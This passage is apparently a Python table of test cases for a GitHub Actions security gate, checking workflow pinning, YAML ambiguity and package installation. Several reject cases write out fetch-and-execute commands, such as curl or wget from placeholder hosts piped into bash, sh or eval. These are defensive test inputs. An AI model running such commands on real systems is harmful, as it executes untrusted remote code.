     add(ZZ, wf("      - run: |\n          false\n          true\n", pre="defaults:\n  run:\n    shell: bash {0}\n")),
     r"SHELL: .*zz\.yml defaults\.run\.shell is `bash \{0\}`"),
    (A, "X13 docker run with a digest image (round 4)",
     add(ZZ, wf(f"      - run: docker run --rm -e A=1 ocaml/opam@sha256:{D64} opam --version\n")),
     None),
    (A, "X14 container by digest (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra=f"    container:\n      image: ocaml/opam@sha256:{'b' * 64}\n")),
     None),
    (A, "X15 local docker action by digest (round 4)",
     add(".github/actions/d/action.yml", f"name: d\nruns:\n  using: docker\n  image: docker://ocaml/opam@sha256:{'c' * 64}\n"),
     None),
    (R, "X17 registered github-script before SOE writes GITHUB_PATH (round 4)",
     add(ZZ, wf(f"      - uses: {GS}\n        with:\n          script: require('fs').appendFileSync(process.env.GITHUB_PATH, '/tmp/e')\n"
                f"      - uses: {SOE}\n")),
     r"PRE-SOE-STEP: .*step 1 `actions/github-script@f28e40c7\w+` runs before setup-ocaml-env"),
    (A, "X18 docker run of a locally built tag (round 4)",
     add(ZZ, wf("      - run: docker build -t local:ci .\n      - run: docker run --rm local:ci true\n")),
     None),

    # ═══ round 4 hardening (N..): spellings the plan's prototype did not try ═══
    (R, "N01 SOE in a job with a (digest-pinned) container (round 4)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n", jextra=f"    container: ocaml/opam@sha256:{D64}\n")),
     r"SOE-ENV: .*job `planted` runs in a `container:`"),
    (R, "N02 SOE spelled in another letter case (macOS/Windows runners fold case) (round 4)",
     add(ZZ, wf("      - run: echo poison\n      - uses: ./.github/actions/Setup-OCaml-Env\n")),
     (r"SOE-CALL: .*spells setup-ocaml-env `\./\.github/actions/Setup-OCaml-Env`", r"PRE-SOE-STEP: ")),
    (R, "N03 SOE reached through a symlinked directory (round 4)",
     multi(link(".github/actions/soe2", "setup-ocaml-env"),
           add(ZZ, wf("      - run: echo poison\n      - uses: ./.github/actions/soe2\n"))),
     (r"SOE-CALL: .*spells setup-ocaml-env `\./\.github/actions/soe2`", r"PRE-SOE-STEP: ")),
    (R, "N04 SOE called twice in one job (round 4)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n      - run: echo /tmp/e >> \"$GITHUB_PATH\"\n      - uses: {SOE}\n")),
     r"SOE-CALL: .*calls setup-ocaml-env 2 times"),
    (R, "N05 SOE as a job-level uses (round 4)",
     add(ZZ, f"name: p\non: workflow_dispatch\njobs:\n  p:\n    uses: {SOE}\n"),
     r"SOE-CALL: .*job `p` calls setup-ocaml-env as a job-level"),
    (R, "N06 opam via `bash -c` string (round 4)",
     add(ZZ, wf("      - run: bash -c 'sudo apt-get install -y opam'\n")),
     r"OPAM-ELSEWHERE: .*a `apt-get` command names opam"),
    (R, "N07 apt operands from stdin via xargs (round 4)",
     add(ZZ, wf("      - run: echo opam | xargs sudo apt-get install -y\n")),
     r"PM-UNRESOLVED-OPERAND: .*`apt-get` under xargs"),
    (R, "N08 a literal assignment re-bound by a for loop (round 4)",
     add(ZZ, wf("      - run: |\n          P=jq\n          for P in opam; do sudo apt-get install -y $P; done\n")),
     r"PM-UNRESOLVED-OPERAND: .*`\$P` in a `apt-get` command"),
    (R, "N09 apt operand from a command substitution (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y \"$(echo opam)\"\n")),
     r"PM-UNRESOLVED-OPERAND: .*in a `apt-get` command is an expansion"),
    (R, "N10 apt glob operand (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y 'op?m'\n")),
     r"PM-UNRESOLVED-OPERAND: .*`op\?m` in a `apt-get` command"),
    (R, "N11 apt regex operand (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y op.m\n")),
     r"PM-UNRESOLVED-OPERAND: .*apt operand `op\.m` is not a plain package name"),
    (R, "N12 `python3 -m pip install opam` (round 4)",
     add(ZZ, wf("      - run: python3 -m pip install opam\n")),
     r"OPAM-ELSEWHERE: .*a `pip` command names opam"),
    (R, "N13 curl | sudo -E bash (round 4)",
     add(ZZ, wf("      - run: curl -fsSL https://example.com/i.sh | sudo -E bash\n")),
     r"FETCH-EXEC: .*pipes fetched text into `bash`"),
    (R, "N14 curl | tee | sh (round 4)",
     add(ZZ, wf("      - run: curl -fsSL https://example.com/i.sh | tee /tmp/i | sh\n")),
     r"FETCH-EXEC: .*pipes fetched text into `sh`"),
    (R, "N15 eval \"$(curl ...)\" (round 4)",
     add(ZZ, wf("      - run: eval \"$(curl -fsSL https://example.com/env)\"\n")),
     r"FETCH-EXEC: .*runs fetched text as a program"),
    # N16 was an ACCEPT case (stdin is data, not the program) until round 6
    # made 8f an allow-list: an inline program can exec its stdin, and the
    # gate does not read it (C-202 amended).
    (R, "N16 curl | python3 -c: refused since the FETCH_CONSUMERS allow-list (round 4, round 6)",
     add(ZZ, wf("      - run: curl -fsS https://api.github.com/x | python3 -c 'import sys,json; print(json.load(sys.stdin))'\n")),
     r"FETCH-EXEC: .*pipes fetched text into `python3`, which is not in FETCH_CONSUMERS"),
    (R, "N17 curl -o /usr/local/bin/opam from anywhere (round 4)",
     add(ZZ, wf("      - run: sudo curl -fsSL -o /usr/local/bin/opam https://example.com/o\n")),
     r"OPAM-ELSEWHERE: .*writes a file named opam with `curl`"),
    (R, "N18 an opam release binary from a mirror (round 4)",
     add(ZZ, wf("      - run: curl -fsSLo /tmp/o https://mirror.example/opam-2.1.6-x86_64-linux\n")),
     r"OPAM-ELSEWHERE: .*fetches opam outside"),
    (A, "N19 cloning opam-repository is not installing opam (round 4)",
     add(ZZ, wf("      - run: git clone --depth 1 https://github.com/ocaml/opam-repository /tmp/r\n")),
     None),
    (R, "N20 docker pull of a locally built tag (a pull fetches from a registry) (round 4)",
     add(ZZ, wf("      - run: docker build -t local:ci .\n      - run: docker pull local:ci\n")),
     r"FLOATING-IMAGE: .*`docker pull` of `local:ci` \(not a digest \(a pull always fetches"),
    (R, "N21 docker run with an option outside the flag table (round 4)",
     add(ZZ, wf(f"      - run: docker run --frobnicate x ocaml/opam@sha256:{D64} true\n")),
     r"FLOATING-IMAGE: .*option `--frobnicate` is not in this gate's flag table"),
    (R, "N22 docker global option before the subcommand (round 4)",
     add(ZZ, wf("      - run: docker --context other run ocaml/opam:latest true\n")),
     r"FLOATING-IMAGE: .*global options before the subcommand"),
    (R, "N23 docker $IMG re-assigned in the run block (round 4)",
     add(ZZ, wf("      - run: |\n          IMG=ocaml/opam:latest\n          docker run --rm \"$IMG\" true\n",
                pre=f"env:\n  IMG: ocaml/opam@sha256:{D64}\n")),
     r"FLOATING-IMAGE: .*`IMG` is assigned in this run block"),
    (R, "N23b docker $IMG re-bound by `read` in the run block (round 4)",
      add(ZZ, wf("      - run: |\n          read IMG < /tmp/img\n          docker run --rm \"$IMG\" true\n",
                 jextra=f"    env:\n      IMG: ocaml/opam@sha256:{D64}\n")),
     r"FLOATING-IMAGE: .*`IMG` is assigned in this run block"),
    (A, "N24 docker $IMG from a digest in job env (round 4)",
     add(ZZ, wf("      - run: docker run --rm \"$IMG\" true\n", jextra=f"    env:\n      IMG: ocaml/opam@sha256:{D64}\n")),
     None),
    (R, "N25 podman run by tag (round 4)",
     add(ZZ, wf("      - run: podman run --rm ocaml/opam:latest true\n")),
     r"FLOATING-IMAGE: .*`podman run` of `ocaml/opam:latest`"),
    (R, "N26 docker run with -it cluster then a tag (round 4)",
     add(ZZ, wf("      - run: docker run -it -e X=1 --name n ocaml/opam:5.1 true\n")),
     r"FLOATING-IMAGE: .*`docker run` of `ocaml/opam:5\.1`"),
    (R, "N27 container from a matrix of tags (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra="    strategy:\n      matrix:\n        img: [ocaml/opam:5.1]\n    container: ${{ matrix.img }}\n")),
     r"FLOATING-IMAGE: .*container `ocaml/opam:5\.1` is not pinned"),
    (A, "N28 container from a matrix of digests (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra=f"    strategy:\n      matrix:\n        img: [ocaml/opam@sha256:{D64}]\n    container: ${{{{ matrix.img }}}}\n")),
     None),
    (R, "N29 RUSTUP_TOOLCHAIN: stable in job env (round 4)",
     add(ZZ, wf("      - run: cargo build\n", jextra="    env:\n      RUSTUP_TOOLCHAIN: stable\n")),
     r"FLOATING-TOOLCHAIN: .*env RUSTUP_TOOLCHAIN `stable`"),
    (R, "N30 RUSTUP_TOOLCHAIN=nightly in run text (round 4)",
     add(ZZ, wf("      - run: RUSTUP_TOOLCHAIN=nightly cargo build\n")),
     r"FLOATING-TOOLCHAIN: .*`RUSTUP_TOOLCHAIN=nightly` is not an exact toolchain"),
    (R, "N31 rust-toolchain.toml with channel stable (round 4)",
     add("rust-toolchain.toml", "[toolchain]\nchannel = \"stable\"\n"),
     r"FLOATING-TOOLCHAIN: rust-toolchain\.toml selects rust channel `stable`"),
    (A, "N32 rust-toolchain.toml with an exact channel (round 4)",
     add("rust-toolchain.toml", "[toolchain]\nchannel = \"1.99.1\"\n"),
     None),
    (R, "N33 cargo +1.99 (a minor floats) (round 4)",
     add(ZZ, wf("      - run: cargo +1.99 build\n")),
     r"`cargo \+1\.99` selects a toolchain that is not an exact"),
    (A, "N34 rustup component add with an exact toolchain (round 4)",
     add(ZZ, wf("      - run: rustup component add clippy --toolchain 1.99.1\n")),
     None),
    (R, "N35 duplicate `run` key hides the first value from safe_load (round 4)",
     add(ZZ, wf("      - run: sudo apt-get install -y opam\n        run: echo ok\n")),
     r"YAML-AMBIGUOUS: .*zz\.yml line \d+: duplicate key `run`"),
    (R, "N36 a Unicode line separator (YAML 1.1 and 1.2 disagree) (round 4)",
     add(ZZ, wf("      - run: echo hi # x\u2028      - run: echo there\n")),
     r"YAML-AMBIGUOUS: .*zz\.yml contains a NEL, LS, PS or bare CR"),
    (R, "N37 a `<<` merge key without an anchor (round 4)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n  planted:\n    <<: {runs-on: ubuntu-latest}\n    steps:\n      - run: echo\n"),
     r"YAML-ALIAS: .*zz\.yml line \d+: a `<<` merge key"),
    (R, "N38 a job id YAML 1.1 reads as a boolean (round 4)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n  yes:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     r"YAML-AMBIGUOUS: .*key `yes` is read by YAML 1\.1 as a bool"),
    (R, "N39 a newly registered repo that nothing classifies (round 4)",
     reg("evil/toolchain", "3" * 40, "v1.0.0"),
     r"UNCLASSIFIED-ACTION: evil/toolchain is registered"),
    (R, "N40 a node (JavaScript) local action (round 4)",
     add(".github/actions/n/action.yml", "name: n\nruns:\n  using: node20\n  main: index.js\n"),
     r"LOCAL-ACTION: \.github/actions/n/action\.yml has runs\.using `node20`"),
    (R, "N41 a directory with both action.yml and action.yaml (round 4)",
     multi(add(".github/actions/b/action.yml", "name: b\nruns:\n  using: composite\n  steps: []\n"),
           add(".github/actions/b/action.yaml", "name: b\nruns:\n  using: composite\n  steps: []\n")),
     r"LOCAL-ACTION: \.github/actions/b holds both"),
    (R, "N42 a local action that does not exist (round 4)",
     add(ZZ, wf("      - uses: ./.github/actions/missing\n")),
     r"LOCAL-ACTION: .*`\./\.github/actions/missing` \(line \d+\): no action\.yml/action\.yaml"),
    (R, "N43 a job-level local workflow that does not exist (round 4)",
     add(ZZ, "name: p\non: workflow_dispatch\njobs:\n  p:\n    uses: ./.github/workflows/nope.yml\n"),
     r"LOCAL-ACTION: .*job `p` calls `\./\.github/workflows/nope\.yml`"),
    (R, "N44 a local reference with an @ref (round 4)",
     add(ZZ, wf("      - uses: ./.github/actions/setup-ocaml-env@v1\n")),
     r"LOCAL-ACTION: .*a local reference cannot carry an `@ref`"),
    (R, "N45 text after the version comment (round 4)",
     add(ZZ, wf(f"      - uses: {CO} trailing\n")),
     r"UNSCANNED-USES: .*is followed by `# v4\.4\.0 trailing`"),
    (R, "N46 a `uses` key that is not a step's (round 4)",
     add(ZZ, wf(f"      - uses: {GS}\n        with:\n          uses: ocaml/setup-ocaml@v3\n          script: x\n")),
     r"UNSCANNED-USES: .*a `uses` key that is not a step's or a job's \(`ocaml/setup-ocaml@v3`\)"),
    (R, "N47 a new composite with shell: sh (round 4)",
     add(".github/actions/s/action.yml", "name: s\nruns:\n  using: composite\n  steps:\n    - name: x\n      shell: sh\n      run: echo\n"),
     r"SHELL: \.github/actions/s/action\.yml step `x` shell is `sh`"),
    (R, "N48 job-level defaults.run.shell (round 4)",
     add(ZZ, wf("      - run: echo\n", jextra="    defaults:\n      run:\n        shell: bash -e {0}\n")),
     r"SHELL: .*job `planted` defaults\.run\.shell is `bash -e \{0\}`"),
    (R, "N49 opam-devel through opam-packages (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          opam-packages: opam-devel\n")),
     r"SOE-CALL: .*input `opam-packages` has words \['opam-devel'\]"),
    (R, "N50 SOE input as an expression (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          system-packages: ${{{{ inputs.pkgs }}}}\n")),
     r"SOE-CALL: .*input `system-packages` is not a literal string"),
    (R, "N51 a variable assigned from a `${{ }}` expression (round 4)",
     add(ZZ, wf("      - run: |\n          P=${{ inputs.pkgs }}\n          pip install $P\n")),
     r"PM-UNRESOLVED-OPERAND: .*`\$P` in a `pip` command"),
    (R, "N52 a glob inside a resolved variable value (round 4)",
     add(ZZ, wf("      - run: |\n          P='op*'\n          conda install $P\n")),
     r"PM-UNRESOLVED-OPERAND: .*`\$P` in a `conda` command"),
    (R, "N53 a composite step deleted (reported as such, not only as a floor) (round 4)",
     sub(COMPOSITE, ("    - name: Pin the local opam packages\n      shell: bash\n      run: |\n"
                     "        set -euo pipefail\n        for f in ./*.opam; do\n"
                     "          opam pin --no-action add \"$(basename \"$f\" .opam).dev\" .\n"
                     "        done\n        opam config report\n", "")),
     r"COMPOSITE-NOT-CANONICAL: .* has 8 steps; CANON_COMPOSITE has 9"),

    # ═══ round 5 (C-202): a case for every refusal branch that had none ═══
    # Modes 1-3: what this gate was first written for.
    (R, "M01 ORPHANED: the required unit-tests job renamed (round 5)",
     sub(UNIT, ("jobs:\n  unit-tests:\n", "jobs:\n  unit-tests-renamed:\n")),
     r"ORPHANED: required context 'unit-tests' is published by no job"),
    (R, "M02 AMBIGUOUS: a second workflow declares the required spec-drift job (round 5)",
     add(ZZ, "name: planted\non: pull_request\njobs:\n  spec-drift:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     r"AMBIGUOUS: required context 'spec-drift' is declared by 2 workflows"),
    (R, "M03 DUPLICATED: unit-tests push un-scoped (PR #531) (round 5)",
     sub(UNIT, ("  push:\n    branches: [main]\n", "  push:\n")),
     r"DUPLICATED: 'unit-tests' is published by a workflow with an unfiltered `push:`"),
    (R, "M04 DUPLICATED: flow-style `on: [push, pull_request]` on a required job (round 5)",
     add(ZZ, "name: planted\non: [push, pull_request]\njobs:\n  spec-drift:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     (r"AMBIGUOUS: required context 'spec-drift'",
      r"DUPLICATED: 'spec-drift' is published by a workflow with an unfiltered `push:`")),
    # Mode 1b (C-202).
    (R, "M05 DISPATCHABLE: workflow_dispatch on the required unit-tests workflow (round 5)",
     sub(UNIT, ("  pull_request:\n", "  workflow_dispatch:\n  pull_request:\n")),
     r"DISPATCHABLE: required context 'unit-tests' is published by \.github/workflows/unit-tests\.yml, which has a `workflow_dispatch:` trigger"),
    (R, "M06 DISPATCHABLE: `on: workflow_dispatch` (a string) on a required job (round 5)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n  perf-ci:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     (r"AMBIGUOUS: required context 'perf-ci'",
      r"DISPATCHABLE: required context 'perf-ci' is published by \.github/workflows/zz\.yml")),
    (R, "M07 DISPATCHABLE: flow-style trigger list (round 5)",
     add(ZZ, "name: planted\non: [pull_request, workflow_dispatch]\njobs:\n  format:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     r"DISPATCHABLE: required context 'format' is published by \.github/workflows/zz\.yml"),
    # Mode 4 and mode 5.
    (R, "M08 SILENT-RETRY: a bounded retry loop with no exhaustion guard (round 5)",
     add(ZZ, wf("      - run: |\n          for i in 1 2 3; do\n            curl -fsS https://example.com/health && break\n            sleep 5\n          done\n")),
     r"SILENT-RETRY: \.github/workflows/zz\.yml :: planted :: step 0, line 1 of its `run:` block"),
    (A, "M09 the same retry loop with a flag and `exit 1` after it (round 5)",
     add(ZZ, wf("      - run: |\n          ok=0\n          for i in 1 2 3; do\n            curl -fsS https://example.com/health && { ok=1; break; }\n            sleep 5\n          done\n          if [ \"$ok\" -ne 1 ]; then exit 1; fi\n")),
     None),
    (R, "M10 a continue-on-error `uses:` with no retry twin (round 5)",
     add(ZZ, wf(f"      - name: attempt 1\n        id: a1\n        continue-on-error: true\n        uses: {UA}\n        with:\n          name: a\n")),
     r"step 'attempt 1' is continue-on-error, so its failure is SWALLOWED"),
    (R, "M11 a `uses:` retry pair whose `with:` blocks drifted (round 5)",
     add(ZZ, wf(f"      - name: attempt 1\n        id: a1\n        continue-on-error: true\n        uses: {UA}\n        with:\n          name: a\n"
                f"      - name: attempt 2\n        if: steps.a1.outcome == 'failure'\n        uses: {UA}\n        with:\n          name: b\n")),
     r"the two `actions/upload-artifact@ea165f8d\w+` attempts have DRIFTED"),
    # Mode 6: the cache client's version, by the registry (boundaries v3.4.0 / v4.2.0).
    (R, "M12 LEGACY-CACHE: actions/cache registered as v3.0.0 (round 5)",
     multi(reg("actions/cache", CACHE_V3_0, "v3.0.0"),
           add(ZZ, wf(f"      - uses: actions/cache@{CACHE_V3_0} # v3.0.0\n        with:\n          path: x\n          key: k\n"))),
     r"LEGACY-CACHE: \.github/workflows/zz\.yml uses `actions/cache@4{40} # v3\.0\.0` \(line \d+\), which talks to GitHub's retired legacy cache service"),
    (R, "M13 LEGACY-CACHE: actions/cache v4.1.0, just below the v4 floor (round 5)",
     multi(reg("actions/cache", CACHE_V4_1, "v4.1.0"),
           add(ZZ, wf(f"      - uses: actions/cache@{CACHE_V4_1} # v4.1.0\n        with:\n          path: x\n          key: k\n"))),
     r"LEGACY-CACHE: .*`actions/cache@5{40} # v4\.1\.0`"),
    (A, "M14 actions/cache v4.2.0, the v4 floor itself (round 5)",
     multi(reg("actions/cache", CACHE_V4_2, "v4.2.0"),
           add(ZZ, wf(f"      - uses: actions/cache@{CACHE_V4_2} # v4.2.0\n        with:\n          path: x\n          key: k\n"))),
     None),
    (R, "M15 LEGACY-CACHE: actions/cache/restore on a bare v2 (round 5)",
     multi(reg("actions/cache", CACHE_V2, "v2"),
           add(ZZ, wf(f"      - uses: actions/cache/restore@{CACHE_V2} # v2\n        with:\n          path: x\n          key: k\n"))),
     r"LEGACY-CACHE: .*`actions/cache/restore@7{40} # v2`"),
    # Mode 7: an image announced for retirement (C-202).
    (R, "M16 DEPRECATED-RUNNER: a job on ubuntu-22.04 (round 5)",
     add(ZZ, job("ubuntu-22.04")),
     r"DEPRECATED-RUNNER: \.github/workflows/zz\.yml job 'planted' runs on `ubuntu-22\.04`.*unsupported from 2027-04-17"),
    (R, "M17 DEPRECATED-RUNNER: Ubuntu-22.04-ARM through a matrix, mixed case (round 5)",
     add(ZZ, job("${{ matrix.os }}", "    strategy:\n      matrix:\n        os: [ubuntu-24.04, Ubuntu-22.04-ARM]\n")),
     r"DEPRECATED-RUNNER: .*runs on `Ubuntu-22\.04-ARM`"),
    (R, "M18 the required build job back on ubuntu-22.04 (round 5)",
     sub(".github/workflows/ci.yml", ("    runs-on: ubuntu-24.04   # not 22.04: see `format` (C-202)\n", "    runs-on: ubuntu-22.04\n")),
     r"DEPRECATED-RUNNER: \.github/workflows/ci\.yml job 'build' runs on `ubuntu-22\.04`"),
    # 8a.
    (R, "M19 a bare CR line break, which only YAML 1.1 reads (round 5)",
     add(ZZ, wf(f"      - uses: {CO}\n").replace("steps:\n", "steps:\r")),
     r"YAML-AMBIGUOUS: \.github/workflows/zz\.yml contains a NEL, LS, PS or bare CR"),
    (A, "M20 CRLF line endings, which both YAML versions read alike (round 5)",
     add(ZZ, wf(f"      - uses: {CO}\n").replace("\n", "\r\n")),
     None),
    (R, "M21 a workflow that is not UTF-8 (round 5)",
     add(ZZ, wf("      - run: echo caf\xe9\n").encode("latin-1")),
     r"FAIL: \.github/workflows/zz\.yml is not valid UTF-8 YAML"),
    (R, "M22 a `uses:` whose value is a YAML list (round 5)",
     add(ZZ, wf("      - uses:\n          - actions/checkout@v4\n")),
     r"UNSCANNED-USES: \.github/workflows/zz\.yml line \d+: a `uses:` value that is not a string"),
    (R, "M23 a non-scalar (complex) mapping key (round 5)",
     add(ZZ, wf("      - run: echo\n        ? [a, b]\n        : x\n")),
     r"YAML-AMBIGUOUS: \.github/workflows/zz\.yml line \d+: a non-scalar mapping key"),
    # 8b and 8d: expressions the gate cannot resolve.
    (R, "M24 container: an unresolvable expression (round 5)",
     add(ZZ, wf("      - run: echo\n", jextra="    container: ${{ inputs.img }}\n")),
     r"FLOATING-IMAGE: .*job `planted` container `\$\{\{ inputs\.img \}\}` is an expression this gate cannot resolve"),
    (R, "M25 a services image from an unresolvable expression (round 5)",
     add(ZZ, wf("      - run: echo\n", jextra="    services:\n      db:\n        image: ${{ inputs.db }}\n")),
     r"FLOATING-IMAGE: .*service `db` `\$\{\{ inputs\.db \}\}` is an expression this gate cannot resolve"),
    (R, "M26 python-version from an unresolvable expression (round 5)",
     add(ZZ, wf(f"      - uses: {SP}\n        with:\n          python-version: ${{{{ inputs.py }}}}\n")),
     r"`actions/setup-python` \(line \d+\) input `python-version: \$\{\{ inputs\.py \}\}` is an expression this gate cannot resolve"),
    # 8e.
    (R, "M27 `rustup self update` and `rustup update` (round 5)",
     add(ZZ, wf("      - run: rustup self update\n      - run: rustup update\n")),
     (r"`rustup self` moves the toolchain or rustup itself",
      r"`rustup update` moves the toolchain or rustup itself")),
    # 8f: a stdin device given as the script (the fourth review's P08/P11).
    (R, "M28 curl | bash /dev/stdin (round 5)",
     add(ZZ, wf(f"      - run: {FETCH} | bash /dev/stdin\n")),
     r"FETCH-EXEC: .*pipes fetched text into `bash`"),
    (R, "M29 python3 /dev/stdin, sh /proc/self/fd/0, bash -- /dev/fd/0 (round 5)",
     add(ZZ, wf(f"      - run: {FETCH} | python3 /dev/stdin\n"
                "      - run: wget -qO- https://x.example/i | sh /proc/self/fd/0\n"
                f"      - run: {FETCH} | bash -- /dev/fd/0\n")),
     (r"pipes fetched text into `python3`", r"pipes fetched text into `sh`",
      r"pipes fetched text into `bash`")),
    (R, "M30b a stdin device spelled another way: //dev/./stdin, /proc/$$/fd/0 (round 5)",
     add(ZZ, wf(f"      - run: {FETCH} | bash //dev/./stdin\n"
                f"      - run: {FETCH} | sh /proc/$$/fd/0\n")),
     (r"pipes fetched text into `bash`", r"pipes fetched text into `sh`")),
    # M30 was an ACCEPT case until round 6 (the script could `source
    # /dev/stdin`, and the gate does not read it).
    (R, "M30 curl | bash ./script.sh: refused since the FETCH_CONSUMERS allow-list (round 5, round 6)",
     add(ZZ, wf(f"      - run: {FETCH} | bash ./scripts/consume.sh\n")),
     r"FETCH-EXEC: .*pipes fetched text into `bash`, which is not in FETCH_CONSUMERS"),
    # 9a.
    (R, "M31 composite: an extra top-level key (round 5)",
     sub(COMPOSITE, ("author: Internal\n", "author: Internal\nevil: x\n")),
     r"COMPOSITE-NOT-CANONICAL: .*top-level keys \[.*'evil'"),
    (R, "M32 composite: a key added under `runs` (round 5)",
     sub(COMPOSITE, ("  using: composite\n", "  using: composite\n  post-if: always()\n")),
     r"COMPOSITE-NOT-CANONICAL: .*runs keys \['post-if', 'steps', 'using'\] / using `composite` differ from the canonical"),
    # 9b.
    (R, "M33 setup-ocaml-env given an unknown input (round 5)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n        with:\n          bogus: x\n")),
     r"SOE-CALL: .*job `planted` passes unknown input `bogus` to setup-ocaml-env"),
    # 9d: package managers the fourth review found missing from PM_WORD.
    (R, "M34 opam via dnf5, eopkg, slackpkg and swupd (round 5)",
     add(ZZ, wf("      - run: sudo dnf5 install -y opam\n      - run: sudo eopkg install -y opam\n"
                "      - run: sudo slackpkg install opam\n      - run: sudo swupd bundle-add opam\n")),
     (r"a `dnf5` command names opam", r"a `eopkg` command names opam",
      r"a `slackpkg` command names opam", r"a `swupd` command names opam")),
    # Shapes the walkers assume, each refused rather than skipped. GitHub
    # rejects most of these files, so they are defensive; each still gets a
    # case, or a refactor could delete the branch with every test green.
    (R, "M35 a job whose `steps` is not a list (round 5)",
     add(ZZ, "name: planted\non: pull_request\njobs:\n  planted:\n    runs-on: ubuntu-24.04\n    steps: nope\n"),
     r"YAML-AMBIGUOUS: .*job `planted` steps is not a list"),
    (R, "M36 a step whose `run` is not a string (round 5)",
     add(ZZ, wf("      - run: [a, b]\n")),
     r"YAML-AMBIGUOUS: .*job `planted` step 1 `run` is not a string"),
    (R, "M37 job and workflow `env:` that are not mappings (round 5)",
     add(ZZ, wf("      - run: echo\n", pre="env: [A]\n", jextra="    env: nope\n")),
     (r"YAML-AMBIGUOUS: .*job `planted` `env` is not a literal mapping",
      r"YAML-AMBIGUOUS: .*workflow `env` is not a literal mapping")),
    (R, "M38 an action file whose `runs` is not a mapping, and one whose `runs.steps` is not a list (round 5)",
     multi(add(".github/actions/r1/action.yml", "name: r1\nruns: nope\n"),
           add(".github/actions/r2/action.yml", "name: r2\nruns:\n  using: composite\n  steps: nope\n")),
     (r"YAML-AMBIGUOUS: \.github/actions/r1/action\.yml: `runs` is not a mapping",
      r"YAML-AMBIGUOUS: \.github/actions/r2/action\.yml: `runs\.steps` is not a list")),
    (R, "M39 `defaults:` that is not a mapping (round 5)",
     add(ZZ, wf("      - run: echo\n", pre="defaults: nope\n")),
     r"SHELL: .*zz\.yml defaults is not a literal mapping"),
    (R, "M40 `services:` that is not a mapping; a container with no image (round 5)",
     add(ZZ, wf("      - run: echo\n", jextra="    services: nope\n    container:\n      options: --cpus 1\n")),
     (r"FLOATING-IMAGE: .*job `planted`: `services` is not a literal mapping",
      r"FLOATING-IMAGE: .*job `planted` container: no literal image")),
    (R, "M41 job env that is not a mapping, in a job that calls setup-ocaml-env (round 5)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n", jextra="    env: nope\n")),
     r"SOE-ENV: .*job `planted` `env:` is not a literal mapping"),
    (R, "M42 setup-ocaml-env `with:` that is not a mapping (round 5)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n        with: nope\n")),
     r"SOE-CALL: .*job `planted` setup-ocaml-env `with:` is not a literal mapping"),
    (R, "M43 a registered action whose `with:` is not a mapping (round 5)",
     add(ZZ, wf(f"      - uses: {SP}\n        with: nope\n")),
     r"FLOATING-TOOLCHAIN: .*`actions/setup-python` \(line \d+\) `with:` is not a literal mapping"),
    (R, "M44 a checkout before setup-ocaml-env whose `with:` is not a mapping (round 5)",
     add(ZZ, wf(f"      - uses: {CO}\n        with: nope\n      - uses: {SOE}\n")),
     r"PRE-SOE-STEP: .*step 1 \(checkout before setup-ocaml-env\) has \['with \(not a mapping\)'\]"),
    (R, "M45 a runs-on group with no labels (round 5)",
     add(ZZ, job("\n      group: big")),
     r"FLOATING-RUNNER: .*runs on `<runs-on group with no labels>`"),
    (R, "M46 a rust-toolchain file that cannot be read (round 5)",
     link("rust-toolchain", "does-not-exist"),
     r"FLOATING-TOOLCHAIN: rust-toolchain unreadable"),
    (R, "M47 the composite deleted: nothing pins opam, and the floors fire (round 5)",
     ("del", COMPOSITE, None),
     (r"FLOATING-TOOLCHAIN: \.github/actions/setup-ocaml-env/action\.yml not found; nothing pins opam",
      r"VACUOUS-SCAN: .*local actions \(8c\): 0 \(floor 1\)")),
    (R, "M48 the composite with no `runs` mapping (round 5)",
     sub(COMPOSITE, ("\nruns:\n  using: composite\n", "\nnoruns:\n  using: composite\n")),
     r"COMPOSITE-NOT-CANONICAL: .*: no `runs` mapping"),
    (R, "M49 the composite's runs.steps not a list (round 5)",
     sub(COMPOSITE, ("  using: composite\n  steps:\n", "  using: composite\n  steps: nope\n  old_steps:\n")),
     r"COMPOSITE-NOT-CANONICAL: .*: runs\.steps is not a list"),
    (R, "M50 a local action path outside the repository (round 5)",
     add(ZZ, wf("      - uses: ./../elsewhere\n")),
     r"LOCAL-ACTION: .*`\./\.\./elsewhere` \(line \d+\): it does not name a path inside the repository"),
    (R, "M51 a step's `uses` reached only through a `<<` merge key (round 5)",
     add(ZZ, wf("      - <<: {uses: ocaml/setup-ocaml@v3}\n        name: merged\n")),
     (r"YAML-ALIAS: .*a `<<` merge key",
      r"UNSCANNED-USES: .*`uses: 'ocaml/setup-ocaml@v3'` was not found as a plain YAML node")),
    (R, "M52 a workflow that is not a mapping (round 5)",
     add(ZZ, "- just\n- a list\n"),
     r"YAML-AMBIGUOUS: \.github/workflows/zz\.yml is not a mapping"),
    (R, "M53 a workflow whose `jobs` is not a mapping (round 5; it crashed the gate)",
     add(ZZ, "name: planted\non: pull_request\njobs: nope\n"),
     r"YAML-AMBIGUOUS: \.github/workflows/zz\.yml: `jobs` is not a mapping"),
    (R, "M54 a composite step whose `env` is not a mapping (round 5; it crashed the gate)",
     sub(COMPOSITE, ("    - name: Install system packages (Linux)\n      if: runner.os == 'Linux'\n",
                     "    - name: Install system packages (Linux)\n      if: runner.os == 'Linux'\n      env: nope\n")),
     r"COMPOSITE-NOT-CANONICAL: .*step 1 `Install system packages \(Linux\)` differs .* in \['env'\]"),
